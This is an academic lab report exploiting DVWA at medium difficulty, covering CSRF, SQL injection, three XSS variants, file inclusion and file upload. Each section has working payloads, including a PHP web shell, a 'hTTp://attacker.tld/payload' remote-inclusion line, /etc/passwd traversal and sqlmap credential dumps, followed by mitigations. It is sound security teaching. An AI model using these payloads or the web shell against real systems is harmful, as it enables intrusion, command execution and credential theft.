# Web Application Security - Technical Report

**Course:** SPTI
**Authors:** David Velasquez, Jesus Pinzon
**Date:** 2026-05-04
**Confidentiality:** Academic use only

---

## Table of Contents

1. [Introduction](#introduction)
2. [Environment](#environment)
3. [Lab Setup](#lab-setup)
   - [Installing DVWA](#installing-dvwa)
   - [Setting MEDIUM difficulty](#setting-medium-difficulty)
   - [Burp Suite as proxy](#burp-suite-as-proxy)
4. [Exploitation Walkthrough](#exploitation-walkthrough)
   - [1. CSRF — Forge admin password change](#1-csrf--forge-admin-password-change)
   - [2. SQL Injection (in-band)](#2-sql-injection-in-band)
   - [3. SQL Injection (Blind)](#3-sql-injection-blind)
   - [4. XSS (Reflected)](#4-xss-reflected)
   - [5. XSS (Stored)](#5-xss-stored)
   - [6. XSS (DOM)](#6-xss-dom)
   - [7. File Inclusion (LFI)](#7-file-inclusion-lfi)
   - [8. File Upload — Web shell](#8-file-upload--web-shell)
5. [Reflection Questions](#reflection-questions)
   - [Q1 — Insecure coding practice per vulnerability](#q1--insecure-coding-practice-per-vulnerability)
   - [Q2 — Hardest vulnerability and bypass strategy](#q2--hardest-vulnerability-and-bypass-strategy)
6. [Improvements](#improvements)
7. [Reflection](#reflection)

---

## Introduction

The objective of this lab is to recognize, exploit, and explain the most common web-application vulnerabilities defined by the OWASP Top 10. We worked against **DVWA (Damn Vulnerable Web Application)** at **MEDIUM** difficulty, exercising eight vulnerabilities end-to-end: CSRF, SQL Injection (both in-band and blind), three XSS variants (Reflected, Stored, DOM), Local File Inclusion, and File Upload. For each one we read the server-side source via DVWA's *View Source* feature, identified the specific insecure pattern, crafted a payload that bypasses the additional medium-level defense, and recorded the result with screenshots. We used **Burp Suite** as the HTTP interceptor for every exercise that required modifying a request that the browser does not let us tamper with directly (file uploads, length-limited form fields, cookie-bound POSTs).

The methodology mirrors the workflow of a black-box web pentest:

1. **Map the target** — read the source, list the parameters that reach a sink (DB, file system, HTML output).
2. **Confirm the vulnerability** with the simplest possible payload (e.g., `' OR '1'='1`).
3. **Identify the medium-level defense** that blocked the simplest payload.
4. **Bypass it** with a tailored payload (case manipulation, nesting, alternate tag, traversal trick, header tampering).
5. **Document mitigation** that would have made the bypass impossible.

---

## Environment

| Component | Details |
|-----------|---------|
| Host OS | Kali Linux (rolling, 6.x kernel) |
| Web stack | Apache 2.4 + PHP 8 + MySQL/MariaDB (DVWA's required stack) |
| Target | DVWA installed via the IamCarron one-line installer |
| DVWA URL | `http://127.0.0.1/DVWA` |
| DVWA credentials | `admin` / `password` (resets to `password` after every DB reset) |
| DVWA difficulty | **Medium** — set in *DVWA Security* before each exercise |
| HTTP interceptor | Burp Suite Community Edition 2024.x (embedded Chromium browser) |
| Auxiliary tools | `curl`, `sqlmap`, `gedit`, `xxd`, browser DevTools |
| Architecture diagram | [`diagrams/lab-architecture.svg`](diagrams/lab-architecture.svg) |

![Lab architecture: browser → Burp Suite → DVWA on local Apache](diagrams/lab-architecture.svg)

The whole lab runs on a single Kali host. Burp acts as a man-in-the-middle proxy between the browser and Apache, which lets us inspect and rewrite every request flowing to DVWA. Where the exercise can be solved with URL editing alone (Reflected/DOM XSS, File Inclusion), Burp is left disabled to keep screenshots clean.

---

## Lab Setup

### Installing DVWA

```bash
sudo bash -c "$(curl --fail --show-error --silent --location \
  https://raw.githubusercontent.com/IamCarron/DVWA-Script/main/Install-DVWA.sh)"
```

The script provisions Apache, PHP, MySQL, the DVWA codebase under `/var/www/html/DVWA`, and a database user named `dvwa`. After it finishes, DVWA is reachable at `http://127.0.0.1/DVWA`.

![DVWA installer finished successfully](screenshots/01-dvwa-install.png)

We logged in once with `admin / password`, clicked **Create / Reset Database**, and confirmed the dashboard loaded.

![DVWA logged in for the first time](screenshots/02-dvwa-dashboard.png)

### Setting MEDIUM difficulty

`DVWA Security → Security Level → Medium → Submit`. The status line at the top of every vulnerability page subsequently reads `Security Level: medium`.

![DVWA security level set to medium](screenshots/03-security-medium.png)

### Burp Suite as proxy

We started Burp Community in a Temporary project, opened the embedded browser via **Proxy → Open browser**, and verified that traffic appeared in **Proxy → HTTP history**. Detailed Burp tips are documented in [`configs/burp-setup.md`](configs/burp-setup.md).

![Burp Suite proxying a DVWA request](screenshots/04-burp-proxy-ready.png)
---

## Exploitation Walkthrough

### 1. CSRF — Forge admin password change

#### View Source — what makes it vulnerable

```php
// MEDIUM
if (isset($_GET['Change'])) {
    if (eregi($_SERVER['SERVER_NAME'], $_SERVER['HTTP_REFERER'])) {
        $pass_new  = $_GET['password_new'];
        $pass_conf = $_GET['password_conf'];
        // ... password update query ...
    }
}
```

The medium-level defense is a **Referer header check**: the page only accepts the password-change request if `$_SERVER['HTTP_REFERER']` contains the server name (`127.0.0.1`). The intent is "only requests originating from our own pages succeed". The flaw: the check uses `eregi()` (case-insensitive substring), so the server name only has to **appear anywhere** in the referrer URL — including the **filename** of an attacker-controlled page.

#### Exploitation

We host an attacker page at any location, but **named `127.0.0.1.html`**, so when the victim's browser opens it and submits a form the Referer becomes `http://anywhere/127.0.0.1.html`, which contains the literal string `127.0.0.1` and therefore satisfies `eregi`.

Full attacker payload: [`configs/127.0.0.1.html`](configs/127.0.0.1.html). Key part:

```html
<form id="csrf"
      action="http://127.0.0.1/DVWA/vulnerabilities/csrf/"
      method="GET">
  <input type="hidden" name="password_new"  value="hacked">
  <input type="hidden" name="password_conf" value="hacked">
  <input type="hidden" name="Change"        value="Change">
</form>
<script>document.getElementById('csrf').submit();</script>
```

We placed the file in Apache's docroot:

```bash
sudo cp configs/127.0.0.1.html /var/www/html/127.0.0.1.html
```

With the admin still logged into DVWA in the same browser, we opened `http://127.0.0.1/127.0.0.1.html`. The auto-submit fires immediately and the password change goes through — the session cookie is attached automatically by the browser because it belongs to the `127.0.0.1` origin.

![CSRF auto-submit confirms password change](screenshots/10-csrf-success.png)

![Login with the new password "hacked" works](screenshots/11-csrf-login-after.png)

#### Why it exists

The application relies on a **header that is not authenticated** (Referer can be spoofed, suppressed, or — as here — satisfied by a crafted filename). It has no anti-CSRF token tying the request to the session.

#### Mitigation

- Issue a per-session, per-form **CSRF token** (random, unpredictable, not readable cross-origin).
- Set the session cookie to **`SameSite=Strict`** so the browser refuses to attach it to cross-site form submissions.
- Optionally validate the **Origin** header (which, unlike Referer, is set by the browser specifically for cross-origin POSTs and cannot be forged with a filename trick).

---

### 2. SQL Injection (in-band)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$id = $_POST['id'];
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

The medium-level defense is `mysqli_real_escape_string` — but it's only useful for **string** parameters that are **quoted** in the query. Here `$id` is concatenated **without quotes** because the developer assumed it would be numeric. Escaping does nothing against an injected SQL fragment that has no quotes to escape.

The form is a `<select>` dropdown sending a POST request, so we cannot type the payload directly. We use Burp to capture the POST and rewrite the `id` field.

#### Exploitation — manual via Burp Repeater

We selected `User ID = 1` in the dropdown, clicked Submit, captured the request in Burp, and right-clicked → **Send to Repeater**. In Repeater the body shows `id=1&Submit=Submit`.

**Confirm injection** — `id=1 OR 1=1`:

![SQLi: OR 1=1 returns every user](screenshots/20-sqli-or11.png)

**Extract credentials** — UNION-based (the table is `dvwa.users`, columns include `user` and `password`):

```
id=0 UNION SELECT user, password FROM users
```

The query becomes `SELECT first_name, last_name FROM users WHERE user_id = 0 UNION SELECT user, password FROM users`. `id=0` returns no rows from the original SELECT, so only the UNION rows appear, each row showing a username paired with its MD5 password hash.

![SQLi: UNION-based credential dump](screenshots/21-sqli-union.png)

#### Exploitation — automated with sqlmap

The exact commands are kept in [`configs/sqlmap-commands.sh`](configs/sqlmap-commands.sh). The key invocation:

```bash
sqlmap \
  -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/" \
  --cookie="security=medium; PHPSESSID=<your-session>" \
  --data="id=1&Submit=Submit" \
  --method=POST -p id --batch \
  -D dvwa -T users --dump
```

sqlmap fingerprints the DBMS as MySQL ≥ 5.0, confirms the injection point, and dumps the `users` table including the password hashes. Once dumped, the hashes (e.g. `5f4dcc3b5aa765d61d8327deb882cf99`) crack to `password` in milliseconds via any rainbow-table or `hashcat -m 0`.

![sqlmap dumping the users table](screenshots/22-sqli-sqlmap-dump.png)
#### Why it exists

The developer treated escaping as a substitute for parameterization. Because the parameter is **numeric and unquoted**, escaping has no effect — there are no quote characters in our payload, so nothing gets escaped.

#### Mitigation

- Use **prepared statements / parameterized queries** (`$stmt->bind_param('i', $id)` in mysqli, `?` placeholder in PDO). Input never participates in the SQL grammar.
- Cast strictly typed parameters: `$id = (int) $_POST['id'];`.
- Apply **least privilege** to the DB user: the application's account should only be able to `SELECT` from `users`, not `LOAD_FILE`, `INTO OUTFILE`, etc.

---

### 3. SQL Injection (Blind)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$id = $_POST['id'];
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

if ($result && mysqli_num_rows($result) > 0) {
    echo '<pre>User ID exists in the database.</pre>';
} else {
    echo '<pre>User ID is MISSING from the database.</pre>';
}
```

Same root cause as #2 — unquoted numeric parameter despite the escape — but this time the page **never echoes data**, only "exists" or "MISSING". We must extract data one bit at a time using boolean or time-based techniques.

#### Exploitation — boolean-based, manual

Question 1 — does the database name start with `d`?

```
id=1 AND SUBSTRING(database(),1,1)='d'
```

The page returns **"User ID exists in the database."** ⇒ true. We confirmed letter-by-letter that the database name is `dvwa`.

Question 2 — first character of the admin password hash?

```
id=1 AND SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)='5'
```

Same procedure. Each true/false answer reveals one character of the MD5 hash.

![Blind SQLi: boolean true vs false](screenshots/25-blind-boolean.png)

#### Exploitation — time-based, when output is identical

If the page rendered identically for both branches (which can happen behind a WAF), we'd switch to:

```
id=1 AND IF(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)='5', SLEEP(5), 0)
```

The server delay encodes the boolean answer.

#### Exploitation — automated with sqlmap

```bash
sqlmap \
  -u "http://127.0.0.1/DVWA/vulnerabilities/sqli_blind/" \
  --cookie="security=medium; PHPSESSID=<your-session>" \
  --data="id=1&Submit=Submit" \
  --method=POST -p id --batch \
  --technique=BT \
  -D dvwa -T users --dump
```

`--technique=BT` restricts sqlmap to **B**oolean and **T**ime-based blind, since UNION isn't applicable here.

![sqlmap dumping the users table over a blind injection](screenshots/26-blind-sqlmap.png)

#### Why it exists

Identical to #2: numeric, unquoted parameter where escaping is a no-op.

#### Mitigation

Same as #2. Additionally, the blind variant is a strong reminder that **error suppression is not a defense** — even fully silent endpoints leak data through observable side-channels (boolean response differences, response time).

---

### 4. XSS (Reflected)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$name = str_replace('<script>', '', $_GET['name']);
echo "<pre>Hello {$name}</pre>";
```

The medium defense is a **single-pass `str_replace` against the literal lowercase string `<script>`**. It is trivially bypassable in three independent ways: case manipulation, nesting that re-forms `<script>` after one replacement, or any non-`<script>` payload (image, svg, body…).

#### Exploitation

The path is `vulnerabilities/xss_r/` and the parameter is `name`. We tried the obvious payload first to confirm the filter:

```
http://127.0.0.1/DVWA/vulnerabilities/xss_r/?name=<script>alert(1)</script>
```

Stripped — no alert. Three working bypasses:

**Bypass A — case manipulation** (`str_replace` is case-sensitive):

```
?name=<sCript>alert(1)</sCript>
```

**Bypass B — nesting** (after replacing the inner `<script>`, the outer reforms):

```
?name=<scr<script>ipt>alert("Reflected")</script>
```

**Bypass C — alternate tag** (the filter only knows about `<script>`):

```
?name=<img src=x onerror=alert("Reflected")>
```

We used Bypass C in the screenshot because it is the most realistic in the wild (modern WAFs frequently miss it).

![Reflected XSS via <img onerror>](screenshots/30-xss-reflected.png)

#### Why it exists

A blacklist filter that targets **one specific spelling** of one specific tag will always miss alternative spellings, encodings, and tags. Blacklists are the wrong model for output safety.

#### Mitigation

- Apply **`htmlspecialchars($name, ENT_QUOTES, 'UTF-8')`** before echoing user input into HTML.
- Set a **strict `Content-Security-Policy`** header (e.g. `default-src 'self'; script-src 'self'`) — defence in depth that blocks inline event handlers like `onerror=`.

---

### 5. XSS (Stored)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$message = trim($_POST['mtxMessage']);
$message = strip_tags(addslashes($message));
$message = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $message);

$name    = trim($_POST['txtName']);
$name    = str_replace('<script>', '', $name);
$name    = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $name);
```

The `Message` field is well-defended (`strip_tags` removes any tag), but the **Name field is not** — only the literal `<script>` string is filtered. Additionally, the form imposes a `maxlength="10"` only on the client side (HTML attribute), so we can defeat it with Burp.

#### Exploitation

1. Burp **Intercept on**.
2. In the guestbook form: type any short name and short message, click **Sign Guestbook**.
3. Burp captures the POST. We rewrite the body:

   ```
   txtName=<sCript>alert("Stored")</sCript>&mtxMessage=hi&btnSign=Sign+Guestbook
   ```

4. Forward the request, intercept off, re-load the guestbook page → the alert fires for **any visitor**.

![Burp tampering the txtName field past the front-end length limit](screenshots/35-xss-stored-burp.png)

![Stored XSS triggers on every guestbook visit](screenshots/36-xss-stored-fired.png)

#### Why it exists

Two compounded bugs:

- **Inconsistent filtering** between fields (`strip_tags` on Message, blacklist on Name).
- **Client-side-only validation** (`maxlength`), which is a usability hint, never a security control — anything sent over the network must be revalidated server-side.

#### Mitigation

- Apply **the same output encoding** (`htmlspecialchars`) to every field rendered into HTML.
- Enforce length at the server, not via HTML attributes.
- Add a CSP that disallows inline scripts.

---

### 6. XSS (DOM)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$default = $_GET['default'];

# Do not allow script tags
if (stripos($default, "<script") !== false) {
    header("location: ?default=English");
    exit;
}
```

The select-language page reads `?default=` from the URL and writes it directly into a `<select>` block in the HTML. The medium defense uses `stripos` to look for the **substring `<script`** (case-insensitive) and redirects if found. It does not validate where in the HTML the value will land — and any payload that does not start with `<script` survives.

The output context is roughly:

```html
<select name="default">
  <option value="English">English</option>
  ...
  <option value="VALUE_FROM_QUERY">VALUE_FROM_QUERY</option>
</select>
```

So our payload has to **break out of the `<select>`** first.

#### Exploitation

URL-encoded payload (Burp Decoder helps):

```
http://127.0.0.1/DVWA/vulnerabilities/xss_d/?default=</option></select><img src=x onerror=alert("DOM")>
```

URL-encoded form (what actually ends up in the browser bar):

```
?default=%3C%2Foption%3E%3C%2Fselect%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%22DOM%22)%3E
```

The closing tags terminate the select, the `<img>` injects an event handler, and `<script` never appears in the payload, so the filter doesn't trip.

![DOM XSS via select-option breakout + img onerror](screenshots/40-xss-dom.png)

#### Why it exists

The blacklist (`stripos` for `<script`) targets **one single attack pattern** (`<script>` execution). XSS has dozens of execution vectors that don't require `<script`: `onerror`, `onload`, `onfocus`, `javascript:` URLs in `href`/`src`, SVG `<animate>`, etc. Worse, the filter ignores **context**: the inserted value lands directly in HTML, not text, so any tag character is dangerous.

#### Mitigation

- Encode output for **the specific context** where it will land (HTML body vs HTML attribute vs JS string vs URL). For the `value=` attribute, use `htmlspecialchars($default, ENT_QUOTES)`.
- Better yet, **whitelist** the value — the page only needs to support a handful of language codes, so reject anything that isn't `English`, `French`, `Spanish`, `German`.

---

### 7. File Inclusion (LFI)

#### View Source — what makes it vulnerable

```php
// MEDIUM
$file = $_GET['page'];
$file = str_replace(array("http://", "https://"), "", $file);
$file = str_replace(array("../", "..\\"), "", $file);
include($file);
```

The medium defense is **two single-pass `str_replace` calls**:

- `http://` and `https://` are stripped — intended to block remote inclusion.
- `../` and `..\` are stripped — intended to block path traversal.

Both are case-sensitive and run only once. There are well-known bypasses:

- **Path traversal with `....//`** — when `str_replace` removes the inner `../`, the surrounding characters collapse back into `../`. So `....//etc/passwd` becomes `../etc/passwd` after one pass.
- **Mixed-case scheme** — `hTTp://` survives the lowercase-only filter, allowing remote inclusion.

#### Exploitation — Local File Inclusion

```
http://127.0.0.1/DVWA/vulnerabilities/fi/?page=....//....//....//....//etc/passwd
```

After PHP applies `str_replace('../', '', ...)`, the parameter becomes `../../../../etc/passwd`, which `include()` resolves and dumps into the page.

![LFI: /etc/passwd dumped via the ....// traversal trick](screenshots/50-lfi-passwd.png)

We also documented two adjacent attacks the same filter would not stop in a real-world deployment, even though we did not capture them as separate screenshots:

- **Reading application logs** for log-poisoning → RCE: `?page=....//....//....//....//var/log/apache2/access.log`.
- **Mixed-case scheme bypass for RFI**: `?page=hTTp://attacker.tld/payload` survives the lowercase-only `str_replace` filter; if `allow_url_include` were enabled, this would deliver attacker-controlled PHP.

#### Why it exists

`str_replace` does **one pass** of substitution and is **case-sensitive**. Any blacklist with these properties is bypassable by either nesting the forbidden token inside more characters that re-form it after substitution, or by varying its case.

#### Mitigation

- **Whitelist** the set of allowed page values (e.g. an enum of known view names mapped server-side to file paths).
- Resolve the path with `realpath()` and verify the result is **inside the intended directory**.
- Disable `allow_url_include` and `allow_url_fopen` in `php.ini`.

---

### 8. File Upload — Web shell

#### View Source — what makes it vulnerable

```php
// MEDIUM
$target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
$target_path .= basename($_FILES['uploaded']['name']);

$uploaded_name = $_FILES['uploaded']['name'];
$uploaded_type = $_FILES['uploaded']['type'];
$uploaded_size = $_FILES['uploaded']['size'];

if (($uploaded_type == 'image/jpeg' || $uploaded_type == 'image/png') &&
    ($uploaded_size < 100000)) {
    if (!move_uploaded_file($_FILES['uploaded']['tmp_name'], $target_path)) {
        ...
    }
}
```

The medium defense: accept only `Content-Type: image/jpeg` or `image/png`, plus a 100 KB size cap. The flaw: **`Content-Type` is supplied by the client** in the multipart request — it is not derived from inspecting the bytes. We can therefore upload a `.php` file while declaring it as JPEG.

#### Exploitation

The web shell lives in [`configs/shell.php`](configs/shell.php):

```php
<pre><?php if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?></pre>
```

Procedure:

1. Burp **Intercept on**.
2. DVWA → File Upload page → choose `shell.php` → click **Upload**.
3. Burp captures the multipart POST. We modify the file's `Content-Type` header from `application/octet-stream` (or `application/x-php`, depending on the OS MIME map) to `image/jpeg` and forward.

![Burp tampering the upload Content-Type to image/jpeg](screenshots/60-upload-burp.png)
![DVWA confirms the .php file was saved](screenshots/61-upload-success.png)

DVWA echoes the success message with the saved path: `../../hackable/uploads/shell.php succesfully uploaded!`. We then trigger the shell — Apache executes the saved file as PHP because it ends in `.php`:

```
http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=id
http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=uname%20-a
http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=cat%20/etc/passwd
```

![Web shell executes id under www-data](screenshots/62-upload-rce-id.png)

#### Why it exists

The application uses **client-supplied metadata** (`$_FILES['uploaded']['type']`) as the security signal. That value is whatever the attacker chooses to put into the multipart header, with zero relation to the actual file contents.

#### Mitigation

- Do not trust `$_FILES['uploaded']['type']`. Verify the file by **inspecting its bytes**: `mime_content_type()`, `finfo_file()`, or PHP's `getimagesize()` for image-only uploads.
- **Rename** the file server-side to a generated UUID with the verified extension, so an attacker cannot keep `.php`.
- Store uploads **outside the web root** and serve them through a dedicated endpoint that sets `Content-Type` and never invokes the PHP interpreter.
- As defence in depth, configure Apache so the uploads directory has `php_admin_flag engine off` (or equivalent in `nginx`/PHP-FPM).

---

## Reflection Questions

### Q1 — Insecure coding practice per vulnerability

| # | Vulnerability | Insecure pattern at MEDIUM |
|---|---------------|----------------------------|
| 1 | CSRF | Authentication of the request relies on the `Referer` header, with a substring match (`eregi`) that includes the *filename* — no anti-CSRF token, no SameSite policy. |
| 2 | SQL Injection | `mysqli_real_escape_string` applied to a parameter that is **concatenated unquoted** into the query. Escaping only protects quoted strings, so the escape is a no-op for numeric inputs. |
| 3 | Blind SQLi | Same root cause as #2 — escape on an unquoted numeric parameter. The "blindness" is just the absence of result/error output; data still leaks via boolean / time side-channels. |
| 4 | XSS Reflected | Single-pass `str_replace('<script>', '', …)` blacklist. Defeated by case mismatch, nesting that reforms the tag, or any non-`<script>` execution vector. |
| 5 | XSS Stored | Asymmetric filtering: `Message` field is sanitized but `Name` is not. Compounded by **client-side-only** length validation (`maxlength` HTML attribute). |
| 6 | XSS DOM | `stripos` blacklist for the `<script` substring. Output is inserted into HTML (inside a `<select>`) without context-aware encoding, so any non-`<script` tag (`<img onerror>`, etc.) succeeds after breaking out of the `<select>`. |
| 7 | File Inclusion | Two single-pass, case-sensitive `str_replace` calls trying to strip `../` and `http://`. `....//` reforms `../` after substitution; `hTTp://` defeats the case check. The output is fed directly to `include()`. |
| 8 | File Upload | The MIME-type check trusts the **client-supplied** `Content-Type` header in the multipart request rather than inspecting file bytes. Uploaded `.php` lands in a directory that Apache evaluates as PHP. |

### Q2 — Hardest vulnerability and bypass strategy

The hardest exercise at medium difficulty was **File Upload**, for two reasons:

1. **It required two-step exploitation.** Unlike injection bugs that succeed in a single request, the upload had to (a) land the payload on disk, then (b) be triggered by a **second** request to a path we had to guess. We confirmed the path by reading the success message and by browsing `/DVWA/hackable/uploads/`.
2. **The defense forced us into an out-of-band tool.** A user typing into the form has no way to change the `Content-Type` — that header is set automatically by the browser based on the file extension. Without **Burp Suite** intercepting and rewriting the multipart `Content-Type` from the original (e.g. `application/x-php`) to `image/jpeg`, the upload is rejected at the server with `Your image was not uploaded.`

The additional defense DVWA uses at medium is **MIME-type whitelisting** of `image/jpeg` and `image/png`, plus a 100 KB size cap. We **identified** the defense by reading the source via *View Source*, and **bypassed** it by:

- Ensuring the file body began with arbitrary bytes (PHP doesn't require any image-magic prefix here, only the Content-Type lie).
- Intercepting the upload POST with Burp and rewriting `Content-Type: application/x-php` to `Content-Type: image/jpeg` on the file part — leaving the `.php` extension and the `<?php` body intact.
- Forwarding the modified request and confirming the success message naming our file path under `hackable/uploads/`.

Honourable mention: **CSRF** was the second hardest because it required hosting an attacker page outside DVWA and reasoning about how the browser composes the `Referer` header, rather than producing a single payload that wins immediately.

---

## Improvements

Concrete improvements we would request if asked to harden DVWA's medium difficulty into a "production-acceptable" baseline:

1. **CSRF — use SameSite=Strict and a per-form token.** The Referer check is fundamentally weak; the token + cookie attribute combination is what real frameworks (Laravel, Django, Spring) enforce by default.
2. **SQLi — replace every `mysql*_query` with prepared statements.** The escape pattern is misleading: it suggests safety where there is none. Prepared statements remove the entire class of vulnerabilities.
3. **XSS — adopt context-aware templating.** A template engine that auto-encodes for the current HTML/attr/JS context (Twig, Mustache, JSX) eliminates blacklist bypasses by construction. Pair it with a strict CSP (`script-src 'self'`).
4. **LFI — replace path concatenation with a whitelist enum.** Fewer than ten distinct page values are ever needed; a `$pages = ['home' => '/views/home.php', …]` map removes the need for any traversal filtering.
5. **File upload — verify content, not headers; rename and store outside the web root.** Use `finfo_file()` against the saved bytes; rename to a UUID; keep uploads in `/var/spool/dvwa-uploads/` and serve them through a PHP endpoint that streams with a fixed `Content-Type` and never executes.
6. **Defence in depth — front the application with a WAF (mod_security or Coraza).** Even if the application has a regression, catastrophic patterns (SQL keywords in `id`, `<script>` in any parameter) get logged and blocked before reaching the PHP layer.
7. **Visibility — log every access-denied event with structured fields** (IP, user, parameter, payload). Several of the bypasses we executed left audit trails that would have been actionable for a real-world blue team.

---

## Reflection

This lab forced us to reason about the gap between **a defense that exists** and **a defense that works**. Every page in DVWA's medium difficulty has a guard — a Referer check, a `str_replace`, a Content-Type whitelist, a length attribute. Each guard would feel adequate to a developer who hasn't spent time on the offensive side; each guard collapses to a one-line bypass once the threat model is taken seriously. The recurring lesson is that **blacklists are the wrong mental model for security**: every tag, scheme, traversal token, or MIME type the developer didn't anticipate is a missing rule, and an attacker only needs one.

The most instructive moment was the contrast between in-band and blind SQL injection in exercises 2 and 3. In #2 we recovered credentials in two requests via UNION; in #3 the page emits two strings — "exists" or "MISSING" — and we still extracted exactly the same data, only one bit at a time. It demonstrates concretely why "the page doesn't show errors anymore" is not a fix: any observable difference (page content, response time, redirect target, even response size) is a covert channel for the attacker.

The other useful experience was tooling. We solved the URL-only exercises (Reflected XSS, DOM XSS, LFI) by typing payloads into the address bar; for everything else we needed Burp's interception (File Upload, Stored XSS, SQLi POST). It made the role of an HTTP proxy crystal clear: the browser is a *user-friendly* client that hides the request from us; an attacker doesn't accept those constraints, and our tooling needs to reflect that asymmetry. Pairing manual Burp work with `sqlmap` for the injection exercises also showed when each tool earns its weight — Burp for crafting one careful request, `sqlmap` for industrialising the same payload across thousands of variations.

Finally, reading the source via *View Source* before each exploit was, in hindsight, the single biggest accelerator. Once we read the medium-level guard for each vulnerability, the bypass was usually obvious within seconds. In a real engagement we don't have *View Source*, but the methodology transfers: enumerate the parameters, hypothesise the guard, test that hypothesis with minimal payloads, and only then escalate to the targeted bypass. Black-box testing is the same loop with `View Source` replaced by `error messages, response timing, and educated guessing`.
